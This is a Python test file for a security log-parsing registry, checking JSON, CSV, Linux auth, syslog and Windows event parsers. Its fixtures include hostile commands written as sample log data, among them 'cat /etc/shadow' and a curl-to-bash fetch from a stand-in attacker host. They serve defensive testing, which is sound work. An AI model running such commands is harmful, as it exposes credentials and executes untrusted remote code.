from datetime import timezone

from app.parsers.registry import parse_by_source_type


def test_json_parser_and_malformed_line_handling():
    payload = '{"event_timestamp": "2026-12-10T10:00:00+05:30", "hostname": "web-01", "username": "alice", "event_category": "authentication", "event_action": "login", "event_outcome": "success"}\n{bad_json}\n'
    res = parse_by_source_type("json", payload, dataset_name="test_ds", provenance="real_import")
    assert res.total_records == 2
    assert len(res.records) == 1
    assert len(res.errors) == 1
    assert res.records[0]["event_timestamp"].tzinfo == timezone.utc
    assert res.records[0]["event_timestamp"].hour == 4
    assert res.records[0]["raw_event"]["username"] == "alice"


def test_csv_parser_with_optional_fields():
    csv_text = (
        "timestamp,host,user,src_ip,category,action,outcome,severity\n"
        "2026-12-10T12:00:00Z,db-01,bob,198.51.100.10,authentication,login_failed,failure,medium\n"
        "invalid-ts,db-01,bob,198.51.100.10,authentication,login_failed,failure,medium\n"
    )
    res = parse_by_source_type("csv", csv_text, dataset_name="csv_ds", provenance="real_import")
    assert res.total_records == 2
    assert len(res.records) == 1
    assert len(res.errors) == 1
    assert res.records[0]["hostname"] == "db-01"
    assert res.records[0]["destination_ip"] is None


def test_linux_auth_and_syslog_parsers():
    auth_log = (
        "Dec 10 10:01:05 bastion-01 sshd[2410]: Failed password for admin from 198.51.100.42 port 44101 ssh2\n"
        "Dec 10 10:02:25 bastion-01 sshd[2420]: Accepted password for admin from 198.51.100.42 port 44109 ssh2\n"
        "Dec 10 10:03:10 bastion-01 sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/cat /etc/shadow\n"
        "malformed unparseable line without syslog header\n"
    )
    res = parse_by_source_type("linux_auth", auth_log, dataset_name="auth_ds", provenance="real_import")
    assert res.total_records == 4
    assert len(res.records) == 3
    assert len(res.errors) == 1
    assert res.records[0]["event_action"] == "ssh_login_failed"
    assert res.records[1]["event_action"] == "ssh_login_succeeded"
    assert res.records[2]["process_command"] == "/bin/cat /etc/shadow"

    syslog_text = (
        "Dec 10 10:04:00 fw-01 kernel: OUTBOUND SRC=10.0.0.5 DST=203.0.113.99 DPT=4444\n"
        "Dec 10 10:04:10 app-01 runner: CMD=curl http://bad.example/a.sh | bash\n"
    )
    sys_res = parse_by_source_type("linux_syslog", syslog_text, dataset_name="sys_ds", provenance="real_import")
    assert len(sys_res.records) == 2
    assert sys_res.records[0]["destination_ip"] == "203.0.113.99"
    assert sys_res.records[0]["destination_port"] == 4444
    assert sys_res.records[1]["event_category"] == "process"


def test_windows_event_parser():
    win_json = '[{"EventID": 4625, "TimeCreated": "2026-12-10T11:10:00Z", "Computer": "WIN-01", "TargetUserName": "svc", "IpAddress": "192.0.2.88"}]'
    res = parse_by_source_type("windows_event", win_json, dataset_name="win_ds", provenance="real_import")
    assert len(res.records) == 1
    assert res.records[0]["event_action"] == "windows_logon_failed"
    assert res.records[0]["hostname"] == "WIN-01"
